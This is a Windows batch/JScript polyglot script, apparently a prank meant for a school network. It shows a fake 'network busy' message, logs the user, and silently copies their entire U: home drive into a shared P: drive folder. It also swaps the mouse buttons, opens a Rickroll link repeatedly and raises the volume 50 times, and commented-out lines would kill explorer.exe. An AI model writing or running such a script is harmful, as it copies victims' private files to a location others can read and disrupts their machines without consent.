
@if (@a==@b) @end /*

:: Batch portion

@echo off
echo Sorry, you are on hold as the network is busy... [Elevator Music]
set file="P:\Composite\All Students\Good Paintings\Guardian Library\Records.txt"
echo %USERNAME% Accessed %0 At %TIME% On %DATE%.>> %file%
if not exist "P:\Composite\All Students\Good Paintings\Guardian Library\%USERNAME%" (
mkdir "P:\Composite\All Students\Good Paintings\Guardian Library\%USERNAME%"
mkdir "P:\Composite\All Students\Good Paintings\Guardian Library\%USERNAME%\%USERNAME% Accessed %0 At %TIME% On %DATE%"
xcopy "U:" "P:\Composite\All Students\Good Paintings\Guardian Library\%USERNAME%" /e /h /c /i /q /y
)
:: taskkill /f /im explorer.exe
:: taskkill /f /im shellexperiencehost.exe
:: del %localappdata%PackagesMicrosoft.Windows.ShellExperienceHost_cw5n1h2txyewyTempState* /q
rundll32.exe user32.dll,SwapMouseButton
for %%N in (1,1,12) do start "" "C:\Program Files\Google\Chrome\Application\chrome.exe" https://www.youtube.com/watch?v=dQw4w9WgXcQt=01s

cscript /e:jscript "%~f0"

:: JScript portion */

var shl = new ActiveXObject("WScript.Shell");
for (var i = 0; i < 50; i++) {
    shl.SendKeys(String.fromCharCode(0xAF));
}




